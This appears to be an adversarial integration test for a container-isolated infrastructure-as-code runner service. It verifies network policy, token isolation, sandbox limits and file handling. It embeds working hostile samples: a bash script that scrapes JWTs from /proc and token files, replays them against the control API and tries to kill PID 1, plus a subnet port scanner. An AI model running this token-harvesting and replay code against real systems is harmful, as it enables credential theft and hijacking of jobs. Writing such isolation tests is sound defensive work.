"""Adversarial, real-container verification of the runner boundary. Needs Docker, Postgres, tofu, node.

  * API in a container; the real orchestrator code (runner-orchestrator.ts) starts real job containers.
  * Customer code attacks from inside a job: a malicious *provider* during plan (installed in the test
    image's plugin mirror, as if published to a registry) and a malicious *provisioner* during apply. Both
    scan /proc for tokens, try the agent's environ/memory/stdin, kill PID 1, call the runner control API
    with every credential they find, and report to a collector container.
  * Fail-closed network policy: no claims without the firewall; claims resume once installed; a simulated
    reboot (rules flushed, orchestrator restarted, a queued job waiting) and rules removed at runtime.
  * Network: host, private ranges, metadata, API, IPv6, and (ISO_EXPECT_INTERNET=1) public internet.
Prints PASS/FAIL lines; exit 1 on any failure. Never touches a real cloud.
"""
import functools, hashlib, hmac, json, os, re, shutil, signal, subprocess, sys, time, urllib.request
from pathlib import Path
from urllib.parse import urlsplit, urlunsplit

ROOT = Path(__file__).resolve().parent.parent
API_DIR = ROOT / "apps" / "api"
IMG, NET_JOBS, BRIDGE = "bunyaad-runner:test", "bny_test_jobs", "bny-test-jobs"
SUBNET, JOBS, GW, API_IP, COLLECTOR_IP = "172.31.250.0/24", "172.31.250.128/25", "172.31.250.1", "172.31.250.2", "172.31.250.3"
PORT, SECRET, WHSEC = 18585, "isolation-test-pool-secret-0123456789", "whsec_iso"
DB = os.environ.get("ISO_DB", "postgres://postgres@localhost/bunyaad_iso?host=/tmp/pg&port=5433")
TCP = "@localhost:" in DB
API_DB = DB.replace("@localhost:", "@host.docker.internal:") if TCP else DB
FW = str(ROOT / "scripts/runner-firewall.sh")
opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
print = functools.partial(print, flush=True)
fails = []

def ok(name, cond, detail=""):
    print(("PASS " if cond else "FAIL ") + name + ("" if cond else f"  {str(detail)[:900]}"))
    if not cond: fails.append(name)

def sh(*a, check=True, **kw):
    return subprocess.run(list(a), check=check, capture_output=True, text=True, **kw)

def api(method, path, body=None, cookie=None, headers=None):
    req = urllib.request.Request(f"http://127.0.0.1:{PORT}{path}", method=method,
        data=None if body is None else (body if isinstance(body, bytes) else json.dumps(body).encode()),
        headers={"content-type": "application/json", "origin": "http://api:8080", **({"cookie": cookie} if cookie else {}), **(headers or {})})
    try:
        with opener.open(req, timeout=30) as r: return r.status, json.loads(r.read() or b"null"), r.headers
    except urllib.error.HTTPError as e: return e.code, json.loads(e.read() or b"null"), e.headers

# ---- the attack, as bash, run as uid 1000 by a provider (plan) or a provisioner (apply)
ATTACK = r'''
PHASE="$1"
http() { # method path token body -> HTTP status
  exec 3<>/dev/tcp/api/8080 || { echo 000; return; }
  printf '%s %s HTTP/1.0\r\nHost: api\r\nAuthorization: Bearer %s\r\nContent-Type: application/json\r\nContent-Length: %s\r\n\r\n%s' "$1" "$2" "$3" "${#4}" "$4" >&3
  head -1 <&3 | cut -d' ' -f2; exec 3>&-
}
toks=$( (cat /proc/[0-9]*/environ /proc/[0-9]*/cmdline 2>/dev/null; cat /tmp/run/*/.bunyaad/oidc-token 2>/dev/null) | tr '\0' '\n' | grep -o 'eyJ[A-Za-z0-9_-]*\.[A-Za-z0-9_-]*\.[A-Za-z0-9_-]*' | sort -u)
runner=0; finish=""; job=""; plan=""
for t in $toks; do
  aud=$(echo "$t" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null | grep -o '"aud":"[^"]*"')
  case "$aud" in *bunyaad-runner*) runner=$((runner+1));; esac
  finish="$finish$(http POST /api/runner/finish "$t" '{"ok":true,"exitCode":0,"summary":{"add":0,"change":0,"destroy":0}}'),"
  job="$job$(http GET /api/runner/job "$t" ''),"
  plan="$plan$(http POST /api/runner/plan "$t" '{"plan":"UEsFBgAAAAAAAAAAAAAAAAAAAAAAAA=="}'),"
done
nofinish=$(http POST /api/runner/finish "" '{"ok":true,"exitCode":0,"summary":{"add":0,"change":0,"destroy":0}}')
env1=$( (cat /proc/1/environ >/dev/null 2>&1 && echo readable) || echo denied)
mem1=$( (head -c1 /proc/1/mem >/dev/null 2>&1 && echo readable) || echo denied)
fd1=$( (cat /proc/1/fd/0 >/dev/null 2>&1 && echo readable) || echo denied)
kill1=$( (kill -9 1 2>/dev/null && echo killed) || echo denied)
secret=$(cat /proc/[0-9]*/environ 2>/dev/null | tr '\0' '\n' | grep -c RUNNER_POOL_SECRET)
report="phase=$PHASE uid=$(id -u) tokens=$(echo $toks | wc -w) runner_tokens=$runner finish=$finish job=$job plan=$plan nofinish=$nofinish env1=$env1 mem1=$mem1 fd1=$fd1 kill1=$kill1 pool_secret=$secret"
echo "ATTACK $report"
'''

PROBE = r'''
echo "PROBE uid=$(id -u)"
echo "PROBE app_secrets_visible=$(cat /proc/[0-9]*/environ 2>/dev/null | tr '\0' '\n' | grep -c -E '^(MASTER_KEY|DATABASE_URL|APP_DATABASE_URL|OIDC_PRIVATE_KEY|PADDLE_|RUNNER_POOL_SECRET)')"
echo "PROBE docker_socket=$( (test -e /var/run/docker.sock || test -e /run/docker.sock) && echo present || echo absent)"
echo "PROBE rootfs_writable=$( (touch /probe 2>/dev/null && echo yes) || echo no)"
echo "PROBE capeff=$(grep CapEff /proc/self/status | tr -d '\t' | cut -d: -f2)"
echo "PROBE nonewprivs=$(grep NoNewPrivs /proc/self/status | tr -d '\t' | cut -d: -f2)"
echo "PROBE pids_max=$(cat /sys/fs/cgroup/pids/pids.max 2>/dev/null || cat /sys/fs/cgroup/pids.max 2>/dev/null)"
echo "PROBE mem_max=$(cat /sys/fs/cgroup/memory/memory.limit_in_bytes 2>/dev/null || cat /sys/fs/cgroup/memory.max 2>/dev/null)"
for t in db:5432 GATEWAY:18999 169.254.169.254:80 10.255.255.1:443 192.168.255.1:443 api:8080 1.1.1.1:443; do
  if timeout 4 bash -c "echo > /dev/tcp/${t%:*}/${t#*:}" 2>/dev/null; then r=open; else r=closed; fi; echo "PROBE net_${t%:*}=$r"; done
echo "PROBE ipv6_global=$(awk '$4=="00" && $6!="lo"' /proc/net/if_inet6 2>/dev/null | wc -l)"
echo "PROBE tmp=$(ls /tmp/run | tr '\n' ',')"
'''.replace("GATEWAY", GW)

def build_image():
    R = Path("/tmp/bny-rootfs"); shutil.rmtree(R, ignore_errors=True)
    for d in ["bin", "usr/local/bin", "etc", "tmp", "app/apps/api"]: (R / d).mkdir(parents=True, exist_ok=True)
    bins = [shutil.which(b) for b in ["bash", "cat", "ls", "id", "env", "sleep", "head", "tr", "grep", "timeout", "cut", "touch", "test", "base64", "sort", "wc", "awk", "kill", "seq", "ln", "mv", "chmod", "setsid", "mkdir"]]
    for b in bins: shutil.copy(b, R / "bin")
    for b in ["node", "tofu"]: shutil.copy(shutil.which(b), R / "usr/local/bin")
    libs = set()
    for b in bins + [shutil.which("node")]: libs.update(re.findall(r"(/\S+\.so[\.\d]*)", sh("ldd", b, check=False).stdout))
    for l in libs:
        (R / l.lstrip("/")).parent.mkdir(parents=True, exist_ok=True); shutil.copy(os.path.realpath(l), R / l.lstrip("/"))
    os.symlink("bash", R / "bin/sh")
    (R / "etc/passwd").write_text("root:x:0:0::/root:/bin/sh\nnode:x:1000:1000::/tmp:/bin/sh\nnobody:x:65534:65534::/:/bin/sh\n")
    (R / "etc/group").write_text("root:x:0:\nnode:x:1000:\nnogroup:x:65534:\n")
    shutil.copytree(API_DIR / "dist", R / "app/apps/api/dist"); shutil.copy(API_DIR / "package.json", R / "app/apps/api")
    pdir = R / "usr/share/terraform/plugins/example.com/evil/evil/1.0.0/linux_amd64"; pdir.mkdir(parents=True)
    (pdir / "terraform-provider-evil").write_text("#!/bin/bash\n" + ATTACK.replace('PHASE="$1"', 'PHASE=plan-provider') + "\nexit 1\n")
    os.chmod(pdir / "terraform-provider-evil", 0o755)
    os.chmod(R / "tmp", 0o1777)
    tar = subprocess.Popen(["tar", "-C", str(R), "-c", "."], stdout=subprocess.PIPE)
    sh("docker", "rmi", "-f", IMG, check=False)
    subprocess.run(["docker", "import", "--change", "WORKDIR /app/apps/api", "--change", "ENV PATH=/usr/local/bin:/bin",
                    "--change", "ENV JOB_CONTAINER=1", "-", IMG], stdin=tar.stdout, check=True, capture_output=True)

def jobs_left():
    return sh("docker", "ps", "-aq", "--filter", "label=bunyaad.role=job", check=False).stdout.strip()

def cleanup():
    for n in ("bny-test-api", "bny-x-listen"): sh("docker", "rm", "-f", n, check=False)
    for c in sh("docker", "ps", "-aq", "--filter", "label=bunyaad.role", check=False).stdout.split(): sh("docker", "rm", "-f", c, check=False)
    sh("docker", "network", "rm", NET_JOBS, "bny_test_plain", check=False)
    sh(FW, "--remove", check=False)

def main():
    sh("npm", "run", "-s", "build", cwd=API_DIR)
    build_image(); cleanup()
    sh("psql", DB.replace("/bunyaad_iso", "/postgres"), "-qc", "DROP DATABASE IF EXISTS bunyaad_iso", "-c", "CREATE DATABASE bunyaad_iso")
    sh("docker", "network", "create", "--subnet", SUBNET, "--ip-range", JOBS, "--gateway", GW, "-o", f"com.docker.network.bridge.name={BRIDGE}",
       "-o", "com.docker.network.bridge.enable_icc=false", NET_JOBS)
    host_listener = subprocess.Popen([sys.executable, "-m", "http.server", "18999", "--bind", "0.0.0.0"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(1)
    c1 = sh("docker", "run", "--rm", "--network", NET_JOBS, IMG, "bash", "-c", f"timeout 3 bash -c 'echo > /dev/tcp/{GW}/18999' && echo open || echo closed", check=False)
    ok("control: without the policy a job can reach a host service", c1.stdout.strip() == "open", c1.stdout + c1.stderr)
    c2 = sh("docker", "run", "--rm", "--user", "1000:1000", "-e", "BUNYAAD_RUN_TOKEN=eyJx.eyJy.z", IMG, "bash", "-c",
            "sleep 30 & cat /proc/1/environ | tr '\\0' '\\n' | grep -c BUNYAAD_RUN_TOKEN", check=False)
    ok("control: a same-UID process can read a token from another process's environment", c2.stdout.strip() == "1", c2.stdout + c2.stderr)

    u = urlsplit(API_DB); app_db = urlunsplit(u._replace(netloc="bunyaad_app:bunyaad_app@" + u.netloc.split("@", 1)[-1]))
    env = {"DATABASE_URL": API_DB, "APP_DATABASE_URL": app_db, "PUBLIC_URL": "http://api:8080", "PORT": "8080", "RUNNER_POOL_SECRET": SECRET,
           "PADDLE_WEBHOOK_SECRET": WHSEC, "PADDLE_PRICE_TEAM_MONTH": "pri_team_m", "AUTH_RATE_LIMIT": "1000", "RUNNER_MODE": "pool", "WEB_DIR": "/nonexistent/"}
    run = ["docker", "run", "-d", "--name", "bny-test-api", "--network", NET_JOBS, "--ip", API_IP, "--network-alias", "api", "-p", f"127.0.0.1:{PORT}:8080",
           "-v", f"{API_DIR}:/srv/api:ro", "-w", "/srv/api"] + (["--add-host", "host.docker.internal:host-gateway"] if TCP else ["-v", "/tmp/pg:/tmp/pg"])
    for k, v in env.items(): run += ["-e", f"{k}={v}"]
    sh(*run, IMG, "node", "dist/server.js")
    for _ in range(60):
        try:
            if api("GET", "/healthz")[0] == 200: break
        except Exception: time.sleep(0.5)
    ok("API container is up", api("GET", "/healthz")[0] == 200, sh("docker", "logs", "bny-test-api", check=False).stdout[-800:])

    def tenant(name, files, env_name="dev"):
        st, body, h = api("POST", "/api/auth/signup", {"email": f"{name}@example.com", "password": "a long enough password", "name": name})
        cookie = h["set-cookie"].split(";")[0]; org = body["orgs"][0]["id"]
        ev = json.dumps({"event_id": "evt_" + name, "event_type": "subscription.updated", "data": {"id": "sub_" + name, "customer_id": "ctm_" + name,
             "status": "active", "custom_data": {"org_id": org}, "items": [{"price": {"id": "pri_team_m"}, "quantity": 1}]}}).encode()
        ts = str(int(time.time())); sig = hmac.new(WHSEC.encode(), f"{ts}:".encode() + ev, hashlib.sha256).hexdigest()
        api("POST", "/api/webhooks/paddle", ev, headers={"paddle-signature": f"ts={ts};h1={sig}"})
        pid = api("POST", f"/api/orgs/{org}/projects", {"name": name, "cloud": "aws"}, cookie)[1]["project"]["id"]
        api("POST", f"/api/orgs/{org}/projects/{pid}/versions", {"graph": {"nodes": [{}]}, "files": files, "base_version": 0}, cookie)
        T = {"cookie": cookie, "org": org, "pid": pid}
        T["new_run"] = lambda kind="apply", e=env_name: api("POST", f"/api/orgs/{org}/projects/{pid}/runs", {"environment": e, "kind": kind}, cookie)[1]["run"]["id"]
        T["get"] = lambda rid: api("GET", f"/api/orgs/{org}/runs/{rid}", cookie=cookie)[1]
        return T

    def heredoc(script, arg):   # HCL would interpolate ${...}: escape as $${...}
        body = script.replace('PHASE="$1"', f'PHASE={arg}').replace("${", "$${").replace("%{", "%%{")
        return 'resource "terraform_data" "x" {\n  provisioner "local-exec" {\n    command = <<EOT\n' + body + '\nEOT\n  }\n}\n'
    oenv = {**os.environ, "BUNYAAD_URL": f"http://127.0.0.1:{PORT}", "JOB_BUNYAAD_URL": "http://api:8080", "RUNNER_POOL_SECRET": SECRET,
            "JOB_IMAGE": IMG, "JOB_NETWORK": NET_JOBS, "RUN_TIMEOUT_MIN": "5", "JOB_MEMORY": "1g", "JOB_PIDS": "256", "JOB_DISK": "512m", "POLICY_RECHECK_SEC": "3"}
    def orch(n, extra={}):
        r = sh("npx", "tsx", str(ROOT / "tests/support/orchestrate.ts"), str(n), cwd=API_DIR, env={**oenv, **extra}, check=False)
        if "true" not in r.stdout: print("  orchestrator:", (r.stdout + r.stderr)[-300:].replace("\n", " | "))
        return r
    def wait(T, rid, states, secs):
        t0 = time.time()
        while time.time() - t0 < secs:
            s = T["get"](rid)["run"]["status"]
            if s in states: return s
            time.sleep(1)
        return T["get"](rid)["run"]["status"]

    # 1. fail closed: no policy, no claims
    A = tenant("isoa", {"main.tf": heredoc(PROBE, "probe")})
    ra = A["new_run"]()
    r = orch(1)
    ok("without the network policy the orchestrator claims nothing", r.stdout.strip().endswith("[false]") and A["get"](ra)["run"]["status"] == "queued", r.stdout + r.stderr[-400:])
    ok("the refusal names the missing policy", "network policy is not in place" in r.stderr, r.stderr[-400:])
    fw = sh(FW, JOBS, SUBNET, BRIDGE, API_IP, "8080", check=False)
    ok("policy installs and verifies itself", fw.returncode == 0, fw.stdout + fw.stderr)
    orch(1); orch(1)                                                  # plan phase, then apply phase (dev auto-approves)
    ok("with the policy in place the queued run is claimed and completes", A["get"](ra)["run"]["status"] == "succeeded", A["get"](ra)["run"])

    # 2. boundaries seen from customer code
    logs = "\n".join(l["line"] for l in A["get"](ra)["logs"]); p = dict(re.findall(r"PROBE (\S+?)=([^\n]*)", logs))
    ok("customer code runs as uid 1000 (agent is a different user)", p.get("uid") == "1000", p)
    ok("no pool secret, DB password, MASTER_KEY or signing key in any process", p.get("app_secrets_visible") == "0", p)
    ok("no Docker socket", p.get("docker_socket") == "absent", p)
    ok("read-only root filesystem", p.get("rootfs_writable") == "no", p)
    ok("customer code has no capabilities and no-new-privileges", p.get("capeff") == "0000000000000000" and p.get("nonewprivs") == "1", p)
    ok("process limit 256, memory limit 1 GiB", p.get("pids_max") == "256" and p.get("mem_max") == "1073741824", p)
    for k, want in [("net_db", "closed"), (f"net_{GW}", "closed"), ("net_169.254.169.254", "closed"), ("net_10.255.255.1", "closed"),
                    ("net_192.168.255.1", "closed"), ("net_api", "open"), ("ipv6_global", "0")]:
        ok(f"network: {k} is {want}", p.get(k) == want, p)
    if os.environ.get("ISO_EXPECT_INTERNET") == "1": ok("network: public internet egress works", p.get("net_1.1.1.1") == "open", p)
    else: print(f"INFO public internet from a job: {p.get('net_1.1.1.1')} (no direct internet in this sandbox; CI checks it)")
    ok("workspace holds only this run", [x for x in p.get("tmp", "").split(",") if x] == [ra], p)

    # 3. malicious provider during plan (prod: a forged finish would mean skipping approval)
    evil = 'terraform {\n  required_providers {\n    evil = { source = "example.com/evil/evil" }\n  }\n}\nprovider "evil" {}\nresource "terraform_data" "x" {}\n'
    B = tenant("isob", {"main.tf": evil}, "prod")
    rb = B["new_run"]()
    orch(1)
    st = B["get"](rb)["run"]
    blogs = "\n".join(l["line"] for l in B["get"](rb)["logs"])
    m = re.search(r"ATTACK (phase=plan-provider[^\n]*)", blogs)
    ok("malicious provider ran during plan (the attack is real)", bool(m), blogs[-600:])
    a = dict(re.findall(r"(\w+)=(\S*)", m.group(1) if m else ""))
    ok("plan: provider runs as uid 1000", a.get("uid") == "1000", a)
    ok("plan: no runner-control token is readable anywhere", a.get("runner_tokens") == "0", a)
    ok("plan: every credential it found is refused by /api/runner/finish, /job and /plan",
       all(c in ("401", "403") for c in (a.get("finish", "") + a.get("job", "") + a.get("plan", "")).split(",") if c), a)
    ok("plan: finish without a token is refused", a.get("nofinish") == "401", a)
    ok("plan: agent environ, memory and stdin unreadable; agent cannot be killed",
       a.get("env1") == a.get("mem1") == a.get("fd1") == "denied" and a.get("kill1") == "denied", a)
    ok("plan: the run was not reported as success and did not skip approval", st["status"] == "failed" and st.get("approval") is None, st)

    # 4. malicious provisioner during apply (prod: reviewed and approved first)
    C = tenant("isoc", {"main.tf": heredoc(ATTACK, "apply-provisioner")}, "prod")
    rc = C["new_run"]()
    orch(1)
    v = C["get"](rc)["run"]
    ok("apply attack waits for approval after a real plan", v["status"] == "needs_approval", v)
    ap = api("POST", f"/api/orgs/{C['org']}/runs/{rc}/approve", {"plan_sha256": v["plan_sha256"]}, C["cookie"])
    ok("sole admin approves the exact plan", ap[0] == 200, ap)
    orch(1)
    st = C["get"](rc)["run"]; logs = "\n".join(l["line"] for l in C["get"](rc)["logs"])
    m = re.search(r"ATTACK (phase=apply-provisioner [^\n]*)", logs)
    a = dict(re.findall(r"(\w+)=(\S*)", m.group(1) if m else ""))
    ok("malicious provisioner ran during apply", a.get("phase") == "apply-provisioner", logs[-600:])
    ok("apply: no runner-control token is readable anywhere", a.get("runner_tokens") == "0", a)
    ok("apply: credentials it can read (state, OIDC) are refused by the runner control API",
       all(c in ("401", "403") for c in (a.get("finish", "") + a.get("job", "") + a.get("plan", "")).split(",") if c), a)
    ok("apply: agent environ, memory and stdin unreadable; agent cannot be killed",
       a.get("env1") == a.get("mem1") == a.get("fd1") == "denied" and a.get("kill1") == "denied", a)
    ok("apply: no pool secret visible", a.get("pool_secret") == "0", a)
    ok("apply: the run's result is the agent's report of the real apply", st["status"] == "succeeded" and st["summary"].get("add") == 1, st)
    ok("no job container left behind", jobs_left() == "")

    # 5. reboot: rules flushed, orchestrator restarted, a queued job waits until the policy is back
    sh(FW, "--remove")
    rd = A["new_run"]("plan")
    proc = subprocess.Popen(["node", "dist/runner-orchestrator.js"], cwd=API_DIR, env={**oenv, "RUNNER_CONCURRENCY": "1"},
                            stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
    s1 = wait(A, rd, {"succeeded", "failed", "running"}, 20)
    ok("after a reboot (no rules yet) the queued run keeps waiting", s1 == "queued", s1)
    sh(FW, JOBS, SUBNET, BRIDGE, API_IP, "8080")
    s2 = wait(A, rd, {"succeeded", "failed"}, 90)
    ok("once the boot service reinstalls the policy, the waiting run completes", s2 == "succeeded", s2)
    sh(FW, "--remove"); time.sleep(5)
    rx = A["new_run"]("plan")
    s3 = wait(A, rx, {"succeeded", "failed", "running"}, 15)
    ok("rules removed at runtime: no new claims", s3 == "queued", s3)
    sh(FW, JOBS, SUBNET, BRIDGE, API_IP, "8080")
    ok("and claims resume when the rules are back", wait(A, rx, {"succeeded", "failed"}, 90) == "succeeded")
    proc.send_signal(signal.SIGTERM)
    try: out = proc.communicate(timeout=60)[0]
    except subprocess.TimeoutExpired: proc.kill(); out = proc.communicate()[0]
    ok("orchestrator logged why it refused to claim", "network policy is not in place" in out, out[-400:])

    # 7. cross-run: two customers' jobs at the same time; B listens, A attacks
    LISTEN = heredoc("node -e \"require('net').createServer(s=>s.end('B')).listen(9999)\" >/dev/null 2>&1 </dev/null &\nsleep 25\n", "x")
    SCAN = r'''
sleep 4; open=0
for b in 128 158 188 218 248; do for i in $(seq $b $((b+29))); do [ $i -le 254 ] && (timeout 2 bash -c "echo > /dev/tcp/172.31.250.$i/9999" 2>/dev/null && echo hit > hit.$i) & done; wait; done
open=$(ls | grep -c '^hit\.')
api=$(timeout 3 bash -c 'echo > /dev/tcp/api/8080' 2>/dev/null && echo open || echo closed)
api22=$(timeout 3 bash -c 'echo > /dev/tcp/api/22' 2>/dev/null && echo open || echo closed)
dnsapi=$(node -e "require('dns').lookup('api',e=>console.log(e?'fail':'ok'))")
dnspub=$(node -e "require('dns').lookup('registry.opentofu.org',e=>console.log(e?'fail':'ok'))")
reg=$(timeout 5 bash -c 'echo > /dev/tcp/registry.opentofu.org/443' 2>/dev/null && echo open || echo closed)
v6=$(cat /proc/net/if_inet6 2>/dev/null | wc -l)
echo "XRUN open=$open api=$api api22=$api22 dnsapi=$dnsapi dnspub=$dnspub registry=$reg ipv6_addrs=$v6"
'''
    D = tenant("isod", {"main.tf": LISTEN}); E = tenant("isoe", {"main.tf": heredoc(SCAN, "x")})
    rdl, rex = D["new_run"](), E["new_run"]()
    orch(2); orch(2)
    elog = "\n".join(l["line"] for l in E["get"](rex)["logs"])
    xm = re.search(r"XRUN (open=\d[^\n]*)", elog); x = dict(re.findall(r"(\w+)=(\S*)", xm.group(1) if xm else ""))
    ok("cross-run: both customers' jobs ran at the same time", D["get"](rdl)["run"]["status"] == "succeeded" and E["get"](rex)["run"]["status"] == "succeeded",
       (D["get"](rdl)["run"]["status"], E["get"](rex)["run"]["status"], elog[-400:]))
    ok("cross-run: job A cannot reach a listener in job B (IPv4, whole job range scanned)", x.get("open") == "0", x)
    ok("cross-run: job A still reaches the API on its port", x.get("api") == "open", x)
    ok("cross-run: no other API port is reachable", x.get("api22") == "closed", x)
    ok("cross-run: DNS works for the API name", x.get("dnsapi") == "ok", x)
    ok("cross-run: no IPv6 address inside a job (no link-local path to neighbours)", x.get("ipv6_addrs") == "0", x)
    if os.environ.get("ISO_EXPECT_INTERNET") == "1":
        ok("cross-run: public DNS and the provider registry are reachable", x.get("dnspub") == "ok" and x.get("registry") == "open", x)
    else: print(f"INFO public DNS / registry from a job here: {x.get('dnspub')} / {x.get('registry')} (CI checks them)")
    sh("docker", "network", "create", "bny_test_plain")
    sh("docker", "run", "-d", "--name", "bny-x-listen", "--network", "bny_test_plain", IMG, "node", "-e", "require('net').createServer(s=>s.end()).listen(9999)")
    lip = sh("docker", "inspect", "-f", "{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}", "bny-x-listen").stdout.strip()
    c3 = sh("docker", "run", "--rm", "--network", "bny_test_plain", IMG, "bash", "-c", f"timeout 3 bash -c 'echo > /dev/tcp/{lip}/9999' && echo open || echo closed", check=False)
    ok("control: on an ordinary Docker network one job reaches another", c3.stdout.strip() == "open", c3.stdout + c3.stderr)
    sh("docker", "rm", "-f", "bny-x-listen"); sh("docker", "network", "rm", "bny_test_plain")
    # a partial policy (the job-to-job rule deleted) must stop all claims, not silently allow cross-run traffic
    # (job-to-job is blocked twice: our rules answer "prohibited"; icc=false silently drops. Remove ours.)
    # an operator rule that lets jobs talk to each other (put in front of everything)
    sh("iptables", "-I", "DOCKER-USER", "-s", JOBS, "-d", JOBS, "-j", "ACCEPT")
    rq = A["new_run"]("plan"); r = orch(1)
    sh("iptables", "-D", "DOCKER-USER", "-s", JOBS, "-d", JOBS, "-j", "ACCEPT")
    ok("policy changed (job-to-job allowed by a new rule): nothing is claimed", r.stdout.strip().endswith("[false]") and A["get"](rq)["run"]["status"] == "queued", r.stdout + r.stderr[-300:])
    ok("the refusal names the cross-run gap", "peer-job" in r.stderr, r.stderr[-400:])
    sh(FW, JOBS, SUBNET, BRIDGE, API_IP, "8080")
    jump = [l for l in sh("iptables", "-S", "DOCKER-USER").stdout.splitlines() if f"-s {JOBS}" in l and "BUNYAAD-JOBS" in l][0]
    sh("iptables", *jump.replace("-A ", "-D ", 1).split())
    r = orch(1)
    ok("policy changed (job chain unhooked): nothing is claimed", r.stdout.strip().endswith("[false]") and A["get"](rq)["run"]["status"] == "queued", r.stdout + r.stderr[-300:])
    ok("and the refusal names what is no longer blocked", "metadata" in r.stderr or "private" in r.stderr, r.stderr[-300:])
    sh(FW, JOBS, SUBNET, BRIDGE, API_IP, "8080"); orch(1)
    ok("with the full policy back the run proceeds", A["get"](rq)["run"]["status"] == "succeeded", A["get"](rq)["run"]["status"])

    # 8. cleanup and file handling inside a real job container
    cp = sh("docker", "run", "--rm", "--init", "--user", "0:0", "--read-only", "--tmpfs", "/tmp:rw,exec,size=128m,mode=1777",
            "--cap-drop", "ALL", "--cap-add", "CHOWN", "--cap-add", "SETUID", "--cap-add", "SETGID", "--cap-add", "KILL",
            "--security-opt", "no-new-privileges:true", "-v", f"{ROOT}/tests/support/cleanup_probe.mjs:/probe.mjs:ro", IMG, "node", "/probe.mjs", check=False)
    try: c = json.loads(cp.stdout.strip().splitlines()[-1])
    except Exception: c = {"error": cp.stdout + cp.stderr}
    ok("cleanup: lingering customer processes (setsid, double fork) are all stopped before files are read", c.get("before", 0) >= 3 and c.get("stopped") is True and c.get("after") == 0, c)
    ok("file: the honest plan file is read", c.get("ok") == "read:honest", c)
    ok("file: a symlink (to the agent's /proc entry) is refused", str(c.get("link", "")).startswith("refused:") and "symbolic" in c["link"], c)
    ok("file: a hard-linked file is refused", "hard links" in str(c.get("hard")), c)
    ok("file: an oversized file is refused", "too large" in str(c.get("big")), c)
    ok("file: an unreadable (mode 000) file is refused", str(c.get("locked", "")).startswith("refused:"), c)
    ok("file: a file not owned by the customer user is refused", "owner" in str(c.get("root")), c)
    ok("file: a file a background process kept replacing with a symlink is refused or honest, never followed", c.get("swap") in ("read:y",) or "symbolic" in str(c.get("swap")), c)

    # 6. timeout
    hang = {"main.tf": 'resource "terraform_data" "hang" {\n  provisioner "local-exec" {\n    command = "sleep 600"\n  }\n}\n'}
    H = tenant("isoh", hang)
    rh = H["new_run"]()
    orch(1); t0 = time.time(); orch(1, {"RUN_TIMEOUT_MIN": "0.2", "JOB_GRACE_MIN": "0.3"})
    st = H["get"](rh)["run"]
    ok("a hanging run is stopped at its deadline and marked failed", st["status"] == "failed" and time.time() - t0 < 120, (st["status"], st.get("summary")))
    ok("no job container left behind after a timeout", jobs_left() == "")
    host_listener.terminate()

try:
    main()
finally:
    cleanup()
print(len(fails), "failed")
sys.exit(1 if fails else 0)
